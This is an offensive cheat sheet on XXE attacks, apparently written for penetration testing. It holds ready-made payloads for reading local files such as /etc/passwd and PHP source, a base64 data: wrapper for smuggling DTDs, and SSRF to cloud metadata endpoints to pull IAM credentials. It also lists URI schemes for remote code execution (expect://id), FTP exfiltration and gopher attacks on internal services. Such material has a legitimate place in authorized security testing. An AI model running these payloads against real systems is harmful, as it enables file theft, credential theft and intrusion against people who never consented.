# In-band file read, SSRF, and protocols/wrappers

Distilled from notes 01, 03, 04, 05, 11, 12, 17. Paraphrased. The direct-feedback-channel attacks and the URI schemes that power them.

## Classic in-band file read
```
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck><productId>&xxe;</productId></stockCheck>
```
Reference `&xxe;` in whichever node is reflected. Windows: `file:///c:/boot.ini`, `file:///c:/windows/win.ini`.

### Reading files with forbidden chars
XML forbids raw `<` and `&`; a file containing them (e.g. `/etc/fstab`, PHP source) aborts the parse. Three fixes:
- **php://filter base64** (PHP targets): `<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/path/file.php">` - returns base64, no special chars. Also `resource=index.php` for source disclosure.
- **CDATA-wrap chain** (note 11, Morgan): external DTD defines `%start "<![CDATA["`, `%goodies SYSTEM "file:///..."`, `%end "]]>"`, `%all "%start;%goodies;%end;"`; body references `&all;`.
- **Target clean files**: `/etc/hostname`, `/proc/self/environ` (note 12 - often leaks a service credential), `/sys/power/image_size` (one-line test file).

### data: wrapper (base64-in payload, e.g. to smuggle a nested DTD)
```
<!DOCTYPE test [ <!ENTITY % init SYSTEM "data://text/plain;base64,ZmlsZTovLy9ldGMvcGFzc3dk"> %init; ]><foo/>
```

## SSRF via XXE
Point an external entity at an internal URL. Reflected -> you read the response (two-way); not reflected -> blind SSRF (still critical).
```
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/"> ]>
<r><data>&xxe;</data></r>
```
- **Cloud metadata / IMDS** (AWS 169.254.169.254, also Azure/GCP): enumerate `/latest/meta-data/iam/security-credentials/` then `/<role>` -> temp `AccessKeyId`/`SecretAccessKey`/`Token` (note 03). Hand off to the `ssrf` skill for the full metadata/gopher playbook.
- **Localhost-bound admin services** XXE reaches through the firewall (note 17, PeopleSoft): a `DOCTYPE ... SYSTEM`/`PUBLIC` URL can carry a URL-encoded attack against the internal service (e.g. deploy an Apache Axis service -> RCE), not just a GET.
- **Internal recon**: differential responses/errors map internal hosts/ports even blind (note 19 - SAML import SSRF oracle via error strings).

## Protocols / wrappers (what SYSTEM/entities can speak)
| Scheme | Use |
|---|---|
| file:// | local file read |
| http(s):// | SSRF, OOB callback, fetch remote DTD |
| ftp:// | OOB exfil of newline/large files (HTTP URL-char limits bypassed) |
| gopher:// | craft raw TCP (SSRF->Redis/SMTP); via SSRF skill |
| php://filter | base64 any file (source disclosure, forbidden-char files) |
| expect:// | PHP RCE if expect module enabled: `expect://id` |
| phar:// | PHP: read inside archive + trigger phar-metadata deserialization |
| jar: (Java) | read inside a (remote) ZIP/JAR; stall the download to write a controlled file to /tmp (note 06) |
| netdoc: (Java) | alternative to file:// on Java |
| data: | inline payload (e.g. base64 nested DTD) |

## Notes
- `/etc/passwd` has newlines - fine for in-band reflection but breaks some OOB HTTP exfil (use FTP or `/etc/hostname`).
- Reading via SSRF is subject to the same parser limits (newlines/chars) as file read; base64 via php://filter normalizes it.
- Always confirm you're seeing the fetched resource, not the app's own error page.
